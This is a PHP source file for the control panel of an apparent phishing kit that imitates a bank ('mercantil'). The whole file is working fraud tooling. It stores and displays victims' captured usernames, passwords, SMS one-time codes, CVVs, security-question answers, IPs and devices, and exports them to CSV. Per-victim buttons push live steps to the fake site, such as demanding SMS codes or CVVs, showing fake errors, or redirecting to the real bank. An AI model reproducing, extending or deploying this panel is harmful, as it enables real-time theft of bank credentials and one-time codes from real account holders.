<?php
require __DIR__ . '/lib.php';
session_start();

$CLAVE_PANEL = 'messi1010';   // <-- cámbiala

$P1 = '¿Cuál es el segundo nombre de su hermano(a) mayor?';
$P2 = '¿Cuál es el nombre del bachillerato al que asistió su esposo(a)?';

$ETIQUETAS = array(
    'usr'  => 'Usuario',
    'clv'  => 'Clave',
    'dato' => 'Dato',
    'cvv'  => 'CVV',
    'sms'  => 'Código SMS',
    'prg'  => 'Pregunta 1',
    'prg2' => 'Pregunta 2'
);

$PAGINAS = array(
    'index.html'         => 'Login',
    'carga.php'          => 'Pantalla de espera',
    'errorlogin.php'     => 'Error de login',
    'codigosms.php'      => 'Código SMS',
    'errorsms.php'       => 'Error de SMS',
    'cvv.php'            => 'CVV',
    'cvverror.php'       => 'Error de CVV',
    'preguntas.php'      => 'Preguntas',
    'errorpreguntas.php' => 'Error de preguntas'
);

$ACCIONES = array(
    'errorlogin'     => array('Errorlogin', 'rojo'),
    'sms'            => array('SMS', 'azul'),
    'errorsms'       => array('ErrorSMS', 'rojo'),
    'cvv'            => array('CVV', 'azul'),
    'errorcvv'       => array('Error CVV', 'rojo'),
    'preguntas'      => array('Preguntas', 'azul'),
    'errorpreguntas' => array('ErrorPreguntas', 'rojo'),
    'banco'          => array('Al banco real', 'verde'),
    'cargando'       => array('Cargando', 'gris')
);

if (isset($_GET['salir'])) { session_destroy(); ir('panel.php'); }
if (isset($_POST['clave'])) {
    if (hash_equals($CLAVE_PANEL, (string)$_POST['clave'])) { $_SESSION['pn'] = 1; ir('panel.php'); }
    $err = 'Clave incorrecta';
}
if (empty($_SESSION['pn'])) {
    ?>
<!DOCTYPE html><html lang="es"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>Acceso</title>
<style>body{margin:0;height:100vh;display:flex;align-items:center;justify-content:center;font-family:Arial;background:#004e9b}
form{background:#fff;padding:32px;border-radius:16px;width:300px;text-align:center}
h1{font-size:18px;color:#004e9b;margin:0 0 20px}
input{width:100%;padding:10px;border:1px solid #cfdae6;border-radius:8px;margin-bottom:12px}
button{width:100%;padding:10px;border:0;border-radius:24px;color:#fff;font-weight:700;background:linear-gradient(180deg,#009FDA,#004e9b);cursor:pointer}
.e{color:#f33;font-size:12px;margin-bottom:10px}</style></head><body>
<form method="post"><h1>Panel privado</h1><?php if (!empty($err)) echo '<div class="e">' . h($err) . '</div>'; ?>
<input type="password" name="clave" placeholder="Clave" autofocus required><button>Entrar</button></form></body></html>
    <?php
    exit;
}

if (isset($_POST['gp'])) {
    $n1 = txt(rec($_POST, 'q1'), 180);
    $n2 = txt(rec($_POST, 'q2'), 180);
    aj_guardar(($n1 !== '') ? $n1 : $P1, ($n2 !== '') ? $n2 : $P2);
    ir('panel.php?hecho=' . urlencode('Preguntas guardadas.'));
}

if (isset($_POST['ep'], $_POST['id'])) {
    $n1 = txt(rec($_POST, 'q1'), 180);
    $n2 = txt(rec($_POST, 'q2'), 180);
    if ($n1 === '') $n1 = $P1;
    if ($n2 === '') $n2 = $P2;
    $acc = (rec($_POST, 'ep') === 'errorpreguntas') ? 'errorpreguntas' : 'preguntas';
    $rid = $_POST['id'];
    aj_guardar($n1, $n2);
    db_modificar(function ($db) use ($rid, $n1, $n2, $acc) {
        foreach ($db as $i => $r) {
            if (rec($r, 'id') === $rid) {
                $db[$i]['q1']     = $n1;
                $db[$i]['q2']     = $n2;
                $db[$i]['accion'] = $acc;
                $db[$i]['estado'] = 'enviado';
            }
        }
        return $db;
    });
    ir('panel.php?hecho=' . urlencode('Acción «' . $ACCIONES[$acc][0] . '» enviada a la víctima.'));
}

$db = db_leer();
$aj = aj_leer();
$g1 = ($aj['q1'] !== '') ? $aj['q1'] : $P1;
$g2 = ($aj['q2'] !== '') ? $aj['q2'] : $P2;

if (isset($_GET['acc'], $_GET['id']) && isset($ACCIONES[$_GET['acc']])) {
    $rid = $_GET['id'];
    $rac = $_GET['acc'];
    db_modificar(function ($db) use ($rid, $rac, $g1, $g2) {
        foreach ($db as $i => $r) {
            if (rec($r, 'id') === $rid) {
                $db[$i]['accion'] = $rac;
                $db[$i]['estado'] = 'enviado';
                if ($rac === 'preguntas' || $rac === 'errorpreguntas') {
                    $db[$i]['q1'] = $g1;
                    $db[$i]['q2'] = $g2;
                }
            }
        }
        return $db;
    });
    ir('panel.php?hecho=' . urlencode('Acción «' . $ACCIONES[$rac][0] . '» enviada.'));
}
if (isset($_GET['del'])) {
    $rid = $_GET['del'];
    db_modificar(function ($db) use ($rid) {
        $tmp = array();
        foreach ($db as $r) { if (rec($r, 'id') !== $rid) $tmp[] = $r; }
        return $tmp;
    });
    ir('panel.php?hecho=' . urlencode('Registro eliminado.'));
}
if (isset($_GET['todo'])) {
    db_modificar(function ($db) { return array(); });
    ir('panel.php?hecho=' . urlencode('Todos los registros eliminados.'));
}

if (isset($_GET['csv'])) {
    $csv = "fecha;usuario;clave;datos_recibidos;ip;equipo;navegador;pagina;estado_presencia;accion;intentos\n";
    foreach ($db as $r) {
        $csv .= implode(';', array(rec($r,'ts'), rec($r,'usr'), rec($r,'clv'), str_replace("\n", ' | ', rec($r,'resp')), rec($r,'ip'), rec($r,'equipo'), rec($r,'nav'), rec($r,'pag'), rec($r,'pres'), rec($r,'accion'), rec($r,'intentos', 0))) . "\n";
    }
    header('Content-Type: text/csv; charset=utf-8');
    header('Content-Disposition: attachment; filename="capturas_' . date('Ymd_His') . '.csv"');
    echo "\xEF\xBB\xBF" . $csv;
    exit;
}

$aviso = '';
if (!is_writable(__DIR__)) $aviso = 'La carpeta no tiene permisos de escritura: no se podrá guardar nada.';
elseif (isset($_GET['hecho'])) $aviso = $_GET['hecho'];

$q   = isset($_GET['q']) ? trim($_GET['q']) : '';
$hoy = date('Y-m-d');
$hoyN = 0; $pend = 0; $cod = 0;
foreach ($db as $r) {
    if (substr(rec($r, 'ts'), 0, 10) === $hoy) $hoyN++;
    if (in_array(rec($r, 'estado'), array('esperando', 'enviado'))) $pend++;
    if (rec($r, 'resp') !== '') $cod++;
}

$lista = array();
foreach (array_reverse($db) as $r) {
    if ($q !== '') {
        $blob = strtolower(rec($r,'usr') . ' ' . rec($r,'clv') . ' ' . rec($r,'resp') . ' ' . rec($r,'vivo') . ' ' . rec($r,'ip') . ' ' . rec($r,'pag'));
        if (strpos($blob, strtolower($q)) === false) continue;
    }
    $lista[] = $r;
}

$trozos = array();
foreach ($lista as $r) {
    $trozos[] = rec($r, 'id') . '|' . rec($r, 'resp') . '|' . rec($r, 'vivo');
}
$firma = md5(implode('~', $trozos));

$nuevo_id  = $lista ? rec($lista[0], 'id') : '';
$nuevo_usr = $lista ? rec($lista[0], 'usr') : '';
$ahora     = time();
?>
<!DOCTYPE html>
<html lang="es"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Panel de capturas</title>
<style>
*{box-sizing:border-box}body{margin:0;font-family:Arial;background:#f4f7fa;color:#0d1b2a}
.h{background:#004e9b;color:#fff;padding:16px 26px;display:flex;align-items:center;justify-content:space-between;flex-wrap:wrap;gap:10px}
.h h1{margin:0;font-size:18px}.h p{margin:2px 0 0;font-size:12px;opacity:.75}
.acts{display:flex;gap:8px;flex-wrap:wrap}
.acts a{background:rgba(255,255,255,.12);border:1px solid rgba(255,255,255,.35);color:#fff;padding:7px 12px;border-radius:8px;font-size:12px;font-weight:700;text-decoration:none;cursor:pointer}
.acts .danger{background:#ff5800;border-color:#ff5800}
.acts .off{opacity:.55}
.alerta{display:none;align-items:center;gap:10px;margin:12px 26px 0;padding:12px 14px;border-radius:10px;background:#ffe6e6;border:1px solid #f5b3b3;color:#a01f1f;font-size:13px;font-weight:700}
.alerta.ver{display:flex}
.alerta .x{margin-left:auto;background:#fff;border:1px solid #f5b3b3;border-radius:6px;color:#a01f1f;cursor:pointer;padding:2px 8px;font-weight:700}
.pregbox{margin:14px 26px 0;background:#fff;border:1px solid #cfdae6;border-left:5px solid #009fda;border-radius:12px;padding:14px 16px}
.pregbox .k{font-size:10px;text-transform:uppercase;color:#004e9b;font-weight:700;margin-bottom:8px;letter-spacing:.4px}
.pregbox .filas{display:grid;grid-template-columns:1fr 1fr auto;gap:8px;align-items:center}
.pregbox input{padding:9px 11px;border:1px solid #cfdae6;border-radius:8px;font-size:13px;font-family:Arial;width:100%}
.pregbox button{padding:9px 16px;border:0;border-radius:8px;background:linear-gradient(180deg,#009FDA,#004e9b);color:#fff;font-weight:700;font-size:13px;cursor:pointer;white-space:nowrap}
.pregbox small{display:block;margin-top:7px;font-size:11px;color:#7b8ca0}
.stats{display:grid;grid-template-columns:repeat(4,1fr);gap:12px;padding:18px 26px 4px}
.card{background:#fff;border:1px solid #e2e9f1;border-radius:12px;padding:12px 14px}
.card .k{font-size:10px;text-transform:uppercase;color:#7b8ca0;font-weight:700}
.card .v{font-size:24px;font-weight:700;color:#004e9b;margin-top:4px}
.tools{display:flex;gap:10px;padding:14px 26px;flex-wrap:wrap;align-items:center}
.tools input[type=search]{flex:1;max-width:380px;padding:8px 12px;border:1px solid #cfdae6;border-radius:8px}
.tools button{padding:8px 14px;border:1px solid #cfdae6;background:#fff;border-radius:8px;font-weight:700;cursor:pointer}
.nota{margin:0 26px 8px;padding:8px 12px;border-radius:8px;background:#e8f7ee;color:#16794a;font-size:12px;font-weight:700}
.nota.mal{background:#ffe6e6;color:#c0392b}
.nota.vacia{display:none}
.body{padding:0 26px 26px;overflow-x:auto}
table{width:100%;background:#fff;border:1px solid #e2e9f1;border-radius:12px;border-collapse:collapse;min-width:1080px}
th{background:#eaf1f8;color:#004e9b;font-size:10px;text-transform:uppercase;text-align:left;padding:9px 10px}
td{padding:9px 10px;border-top:1px solid #eef3f8;font-size:12px;color:#33465c;vertical-align:top}
tr.espera td{background:#fffdf5}tr.fresco td{background:#fff5d6}
.mono{font-family:Consolas,monospace}
.clv{font-family:Consolas,monospace;background:#eef6fd;border:1px solid #cfe3f5;border-radius:4px;padding:2px 6px;font-weight:700;color:#0b3d6b;white-space:nowrap}
.pag{display:block;font-size:11px;font-weight:700;color:#0b3d6b;margin-bottom:3px;white-space:nowrap}
.est{display:inline-block;font-size:9px;font-weight:700;padding:3px 7px;border-radius:20px;white-space:nowrap}
.est.a{background:#e8f7ee;color:#16794a}
.est.u{background:#fff7e0;color:#a16207}
.est.s{background:#f1f2f4;color:#6b7280}
.vivo{display:block;font-family:Consolas,monospace;font-size:10.5px;line-height:1.5;color:#8a5a00;background:#fff8e1;border:1px solid #f2dfa8;border-radius:6px;padding:4px 6px;margin-bottom:5px;white-space:pre-line}
.vivo b{color:#b45309}
.respv{font-family:Consolas,monospace;white-space:pre-line;line-height:1.6;display:block}
.pill{font-size:9px;font-weight:700;padding:3px 7px;border-radius:20px;background:#fff0e6;color:#c2410c;white-space:nowrap}
.pill.esp{background:#fff7e0;color:#a16207}.pill.resp{background:#e8f7ee;color:#16794a}.pill.bot{background:#f1ecfd;color:#6b3fd4}
.acc{display:flex;flex-wrap:wrap;gap:4px;max-width:240px}
.acc a{font-size:10px;font-weight:700;text-decoration:none;padding:3px 7px;border-radius:5px;border:1px solid #cfdae6;color:#33465c;background:#fff}
.acc a.azul{border-color:#9fc6e8;color:#004e9b}.acc a.rojo{border-color:#f5b3b3;color:#c0392b}
.acc a.verde{border-color:#a7ddb9;color:#16794a}.acc a.sel{background:#004e9b;border-color:#004e9b;color:#fff}
.preg{display:flex;flex-direction:column;gap:4px;margin-top:7px;width:240px;padding-top:7px;border-top:1px dashed #cfdae6}
.preg input{font-size:10px;padding:3px 6px;border:1px solid #cfdae6;border-radius:5px;font-family:Arial;width:100%}
.preg .dos{display:flex;gap:4px}
.preg .dos button{flex:1;font-size:10px;font-weight:700;padding:4px;border-radius:5px;cursor:pointer;color:#fff}
.preg .dos .b1{background:#009fda;border:1px solid #009fda}
.preg .dos .b2{background:#dc3545;border:1px solid #dc3545}
.rbtns{display:flex;gap:4px;margin-top:5px}
.rbtns a{font-size:10px;padding:3px 6px;border:1px solid #cfdae6;border-radius:5px;text-decoration:none;color:#33465c}
.vacio{padding:36px;text-align:center;color:#7b8ca0;background:#fff;border:1px dashed #cfdae6;border-radius:12px}
.foot{padding:0 26px 18px;font-size:11px;color:#7b8ca0}
@media(max-width:760px){.stats{grid-template-columns:repeat(2,1fr)}.pregbox .filas{grid-template-columns:1fr}}
</style></head>
<body data-nuevo="<?php echo h($nuevo_id); ?>" data-usr="<?php echo h($nuevo_usr); ?>" data-firma="<?php echo $firma; ?>">

<div class="h">
  <div><h1>Panel de capturas</h1><p>mercantil · control en vivo</p></div>
  <div class="acts">
    <a href="panel.php">Actualizar</a>
    <a href="#" id="btnSonido">Sonido: activado</a>
    <a href="panel.php?csv=1">CSV</a>
    <a href="panel.php?todo=1" class="danger" onclick="return confirm('¿Borrar todo?')">Borrar todo</a>
    <a href="panel.php?salir=1">Salir</a>
  </div>
</div>

<div class="alerta" id="alerta">
  <span>🔔</span><span id="alertaTxt"></span>
  <button class="x" onclick="document.getElementById('alerta').classList.remove('ver');document.title='Panel de capturas';">x</button>
</div>

<div class="pregbox">
  <div class="k">Preguntas de seguridad que verá la víctima</div>
  <form method="post" class="filas">
    <input type="hidden" name="gp" value="1">
    <input name="q1" value="<?php echo h($g1); ?>" placeholder="Pregunta 1" maxlength="180">
    <input name="q2" value="<?php echo h($g2); ?>" placeholder="Pregunta 2" maxlength="180">
    <button>Guardar preguntas</button>
  </form>
  <small>Escribe aquí las dos preguntas y pulsa Guardar. Después usa «Enviar preguntas» o «Enviar error» en la fila de la víctima.</small>
</div>

<div class="stats">
  <div class="card"><div class="k">Total</div><div class="v"><?php echo count($db); ?></div></div>
  <div class="card"><div class="k">Hoy</div><div class="v"><?php echo $hoyN; ?></div></div>
  <div class="card"><div class="k">En espera</div><div class="v"><?php echo $pend; ?></div></div>
  <div class="card"><div class="k">Con datos</div><div class="v"><?php echo $cod; ?></div></div>
</div>

<div class="nota<?php echo ($aviso === '') ? ' vacia' : (strpos($aviso, 'permisos') !== false ? ' mal' : ''); ?>" id="nota"><?php echo h($aviso); ?></div>

<form class="tools" method="get">
  <input type="search" name="q" value="<?php echo h($q); ?>" placeholder="Buscar usuario, clave, código o IP...">
  <button>Buscar</button>
</form>

<div class="body">
<?php if (!$lista) { ?>
  <div class="vacio">Sin registros.</div>
<?php } else { ?>
<table>
  <tr><th>#</th><th>Fecha</th><th>Usuario</th><th>Clave</th><th>IP</th><th>Equipo</th><th>Página</th><th>Estado</th><th>Datos recibidos</th><th>Enviar a la víctima</th></tr>
<?php foreach ($lista as $i => $r) {
  $est = rec($r, 'estado');
  $r1  = rec($r, 'q1') !== '' ? rec($r, 'q1') : $g1;
  $r2  = rec($r, 'q2') !== '' ? rec($r, 'q2') : $g2;
  $vivo = json_decode(rec($r, 'vivo'), true);
  $vivoTxt = '';
  if (is_array($vivo)) {
    foreach ($vivo as $ck => $cv) {
      if ($cv === '') continue;
      $lab = isset($ETIQUETAS[$ck]) ? $ETIQUETAS[$ck] : $ck;
      $vivoTxt .= $lab . ': ' . $cv . "\n";
    }
  }

  $pg  = rec($r, 'pag');
  $pgN = isset($PAGINAS[$pg]) ? $PAGINAS[$pg] : ($pg !== '' ? $pg : 'Sin datos');
  $pr  = rec($r, 'pres');
  $tp  = rec($r, 'ts_pres');
  $dif = ($tp !== '') ? ($ahora - strtotime($tp)) : 99999;
  if ($pr === '2')     { $cl = 's'; $et = 'Salió'; }
  elseif ($pr === '0') { $cl = 'u'; $et = 'Ausente'; }
  elseif ($dif > 50)   { $cl = 'u'; $et = 'Ausente'; }
  else                 { $cl = 'a'; $et = 'Activo'; }
?>
  <tr class="<?php echo $i === 0 ? 'fresco' : ($est === 'esperando' ? 'espera' : ''); ?>">
    <td><?php echo $i + 1; ?></td>
    <td><?php echo h(rec($r, 'ts')); ?></td>
    <td class="mono"><?php echo h(rec($r, 'usr')); ?></td>
    <td><span class="clv"><?php echo h(rec($r, 'clv')); ?></span></td>
    <td class="mono"><?php echo h(rec($r, 'ip')); ?></td>
    <td><?php echo h(rec($r, 'equipo')); ?> · <?php echo h(rec($r, 'nav')); ?></td>
    <td>
      <span class="pag"><?php echo h($pgN); ?></span>
      <?php echo $tp !== '' ? '<small style="font-size:10px;color:#7b8ca0">' . h($tp) . '</small>' : ''; ?>
    </td>
    <td>
      <span class="est <?php echo $cl; ?>"><?php echo $et; ?></span>
      <br>
      <?php if (rec($r, 'bot')) echo '<span class="pill bot">bot</span>';
            elseif ($est === 'respondido') echo '<span class="pill resp">respondido</span>';
            elseif ($est === 'enviado') echo '<span class="pill">enviado</span>';
            else echo '<span class="pill esp">esperando</span>';
            if ((int)rec($r, 'intentos') > 0) echo '<br><small>' . (int)rec($r, 'intentos') . ' intento(s)</small>'; ?>
    </td>
    <td><?php
      if ($vivoTxt !== '') {
        echo '<span class="vivo">';
        foreach (explode("\n", trim($vivoTxt)) as $ln) {
          $pos = strpos($ln, ':');
          if ($pos !== false) echo '<b>' . h(substr($ln, 0, $pos + 1)) . '</b>' . h(substr($ln, $pos + 1)) . "\n";
          else echo h($ln) . "\n";
        }
        echo '</span>';
      }
      $txt = rec($r, 'resp');
      if ($txt === '') { if ($vivoTxt === '') echo '—'; }
      else {
        $lineas = explode("\n", $txt);
        echo '<span class="respv">';
        foreach ($lineas as $ln) {
          if (strpos($ln, 'SMS:') === 0)                echo '<b>' . h($ln) . '</b>';
          elseif (strpos($ln, 'ErrorSMS:') === 0)       echo '<span style="color:#c0392b;font-weight:700">' . h($ln) . '</span>';
          elseif (strpos($ln, 'ErrorCVV:') === 0)       echo '<span style="color:#c0392b;font-weight:700">' . h($ln) . '</span>';
          elseif (strpos($ln, 'ErrorPreguntas:') === 0) echo '<span style="color:#c0392b;font-weight:700">' . h($ln) . '</span>';
          elseif (strpos($ln, 'CVV:') === 0)            echo '<b>' . h($ln) . '</b>';
          elseif (strpos($ln, 'Equipo:') === 0)         echo '<span style="color:#6b3fd4;font-weight:700">' . h($ln) . '</span>';
          elseif (strpos($ln, 'Preguntas:') === 0)      echo '<span style="color:#0e7490;font-weight:700">' . h($ln) . '</span>';
          else                                          echo h($ln);
          echo "\n";
        }
        echo '</span>';
      }
    ?></td>
    <td>
      <div class="acc">
<?php foreach ($ACCIONES as $k => $a) { ?>
        <a class="<?php echo $a[1] . (rec($r, 'accion') === $k ? ' sel' : ''); ?>"
           href="panel.php?acc=<?php echo $k; ?>&id=<?php echo urlencode(rec($r, 'id')); ?>"><?php echo $a[0]; ?></a>
<?php } ?>
      </div>
      <form class="preg" method="post" action="panel.php">
        <input type="hidden" name="id" value="<?php echo h(rec($r, 'id')); ?>">
        <input name="q1" value="<?php echo h($r1); ?>" placeholder="Pregunta 1" maxlength="180">
        <input name="q2" value="<?php echo h($r2); ?>" placeholder="Pregunta 2" maxlength="180">
        <div class="dos">
          <button class="b1" name="ep" value="preguntas">Enviar preguntas</button>
          <button class="b2" name="ep" value="errorpreguntas">Enviar error</button>
        </div>
      </form>
      <div class="rbtns"><a href="panel.php?del=<?php echo urlencode(rec($r, 'id')); ?>" onclick="return confirm('¿Eliminar?')">eliminar</a></div>
    </td>
  </tr>
<?php } ?>
</table>
<?php } ?>
</div>
<div class="foot">Mostrando <?php echo count($lista); ?> de <?php echo count($db); ?> · las acciones llegan a la víctima en 3 s</div>

<script>
(function () {
  var AC = null;
  var firma = document.body.getAttribute('data-firma') || '';

  function tono() {
    try {
      if (!AC) AC = new (window.AudioContext || window.webkitAudioContext)();
      if (AC.state === 'suspended') AC.resume();
      var t = AC.currentTime;
      [0, 0.22].forEach(function (off) {
        var o = AC.createOscillator(), g = AC.createGain();
        o.type = 'sine';
        o.frequency.value = 1000;
        g.gain.setValueAtTime(0.0001, t + off);
        g.gain.exponentialRampToValueAtTime(0.26, t + off + 0.02);
        g.gain.exponentialRampToValueAtTime(0.0001, t + off + 0.17);
        o.connect(g); g.connect(AC.destination);
        o.start(t + off); o.stop(t + off + 0.19);
      });
    } catch (e) {}
  }

  var btn = document.getElementById('btnSonido');
  function pintarBoton() {
    var on = localStorage.getItem('pn_sonido') === '1';
    btn.textContent = on ? 'Sonido: activado' : 'Sonido: apagado';
    btn.className = on ? '' : 'off';
  }
  btn.onclick = function (e) {
    e.preventDefault();
    localStorage.setItem('pn_sonido', localStorage.getItem('pn_sonido') === '1' ? '0' : '1');
    pintarBoton();
    if (localStorage.getItem('pn_sonido') === '1') tono();
  };
  pintarBoton();

  document.addEventListener('click', function () {
    if (localStorage.getItem('pn_sonido') === '1' && AC && AC.state === 'suspended') AC.resume();
  });

  function avisar(quien) {
    document.getElementById('alertaTxt').textContent = 'Dato recibido: ' + (quien || 'víctima');
    document.getElementById('alerta').classList.add('ver');
    document.title = '(!) ' + (quien || 'Dato nuevo') + ' · Panel';
    if (localStorage.getItem('pn_sonido') === '1') tono();
  }

  var pausa = 0;
  document.addEventListener('input', function () { pausa = Date.now() + 12000; });

  function refrescar() {
    fetch('panel.php?_r=' + Date.now(), { cache: 'no-store' })
      .then(function (r) { return r.text(); })
      .then(function (html) {
        var d = new DOMParser().parseFromString(html, 'text/html');
        var nb = d.querySelector('.body');
        var ns = d.querySelector('.stats');
        var nn = d.getElementById('nota');
        var ab = document.querySelector('.body');
        var as = document.querySelector('.stats');
        var an = document.getElementById('nota');
        if (nb && ab) ab.innerHTML = nb.innerHTML;
        if (ns && as) as.innerHTML = ns.innerHTML;
        if (nn && an) { an.textContent = nn.textContent; an.className = nn.className; }
        var nf = d.body.getAttribute('data-firma') || '';
        if (nf !== firma) {
          var quien = d.body.getAttribute('data-usr') || '';
          firma = nf;
          avisar(quien);
        }
      })
      .catch(function () {});
  }

  setInterval(function () {
    var a = document.activeElement;
    if (a && (a.tagName === 'INPUT' || a.tagName === 'TEXTAREA' || a.tagName === 'SELECT')) return;
    if (Date.now() < pausa) return;
    refrescar();
  }, 2500);
})();
</script>
</body></html>